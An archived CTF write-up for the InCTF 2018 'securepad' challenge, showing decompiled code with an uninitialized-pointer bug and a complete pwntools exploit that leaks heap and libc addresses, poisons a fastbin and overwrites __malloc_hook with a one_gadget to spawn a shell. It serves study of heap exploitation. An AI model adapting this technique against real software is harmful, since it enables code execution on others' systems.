---
title: Inctf CTF 2018 secured Writeup // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/2018-inctf-Pwn-securepad-writrup.html
published_at: '2018-10-07'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: Know it then hack it!
license: 版权归原作者所有
content_hash: sha256:bb281e9c9e6413c1cdcb8d99f40549406b2eacdcee24f632594fdc9c8e29bfb4
---

> **原文标题**：Inctf CTF 2018 secured Writeup // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/2018-inctf-Pwn-securepad-writrup.html>
> **发布日期**：2018-10-07 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20181008

```
__int64 delete()
{
  void *ptr; // [rsp+10h] [rbp-20h]
  unsigned __int64 i; // [rsp+18h] [rbp-18h]
  __int64 idx; // [rsp+20h] [rbp-10h]

  puts("Enter index");
  idx = (signed int)get_int("Enter index");
  for ( i = 0LL; i <= 9; ++i )
  {
    if ( i == idx )
    {
      ptr = *(void **)(8 * i + table);
      break;
    }
  }
  if ( ptr )
  {
    free(ptr);
    *(_QWORD *)(8 * i + table) = 0LL;
  }
  return 0LL;
}
```

in delete function, when idx = 10, the pointer is not initialized.

```python
#!/usr/bin/env python
# coding=utf-8

from pwn import *

context.terminal = ["tmux","splitw","-h"]

breakpoint = {
    "add":0x555555555153,
    "edit":0x555555555169,
    "delete":0x55555555517F,
    "view": 0x555555555195
}

libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")
# io = process('./securepad', env = {'LD_PRELOAD' : './libc.so.6'})

io = process("./securepad")

def Auth(passwd):
    io.sendlineafter("Enter password",str(passwd))

def Add(passwd,size,data):
    io.recvuntil(">>>")
    io.sendline("1")
    Auth(passwd)
    io.sendlineafter("Enter size",str(size))
    sleep(0.5)
    io.recvuntil("Enter data:")
    io.send(str(data))

def Remove(passwd,idx):
    io.sendlineafter(">>>","3")
    Auth(str(passwd))
    io.sendlineafter("Enter index",str(idx))

def View(passwd,idx):
    io.readuntil(">>>")
    io.sendline('4')
    Auth(passwd)
    io.sendlineafter("Enter index",str(idx))

def Edit(passwd,idx,data):
    io.sendlineafter(">>>","2")
    Auth(passwd)
    io.sendlineafter("Enter index",str(idx))
    sleep(0.5)
    io.send(str(data))

Add("fuck",0x60,"AAAA") # idx = 0
Add("fuck",0x60,"BBBB") # idx = 1

Remove("fuck",1)
Remove("fuck",0)

# gdb.attach(io,'break *0x%x' % breakpoint['add'])

# raw_input('wait to debug')
Add("fuck",0x60,"A") # idx = 0

context.log_level = 'debug'
View("fuck",0)

heap_addr = u64(io.recv(6).ljust(8,'\x00'))
heap_addr = u64(io.recv(6).ljust(8,'\x00'))-0x41

log.success("leak heap addr:{}".format(hex(heap_addr)))

Add("fuck",32,"BBBB") # idx = 1

Edit("fuck",0,p64(0)+p64(0x91))

# sleep(1)

Add("fuck",0x60, p64(0) * 4 + p64(0) + p64(0x21) + p64(0) * 2 + p64(0) + p64(0x21))

Remove('\x00' * 0x3f0 + p64(heap_addr + 0x20),10) # why?
Edit("fuck",0,'A'*0x10)

sleep(1)
View('fuck',0)

print io.readuntil('A'*0x10)

libc_addr = u64(io.recv(6).ljust(8, '\x00')) - 3939072-88
log.success("leak libc base addr:{}".format(hex(libc_addr)))

malloc_hook = libc.symbols['__malloc_hook']
Remove('\x00' * 0x3f0 + p64(heap_addr + 0x10),10)
Edit('fuck',0, p64(libc_addr + malloc_hook - 0x23))

gdb.attach(io,'break *0x%x' % breakpoint['add'])
raw_input('wait to debug')
Add('fuck',0x60,'hack by swing') # split chunk -> fastbin list ,fastbin is "malloc_hook +23"
Add('fuck',0x60,'\x00' * 0x13 + p64(libc_addr + 0xf2519)) # malloc chunk in fastbins,and edit malloc -> one_gadget

Remove('fuck',0)
Remove('\x00' * 0x3f0 + p64(heap_addr + 0x10),10)

# Add("fuck",0x60,'fuck')

io.interactive()
```

EOFCHECKSUM_OK
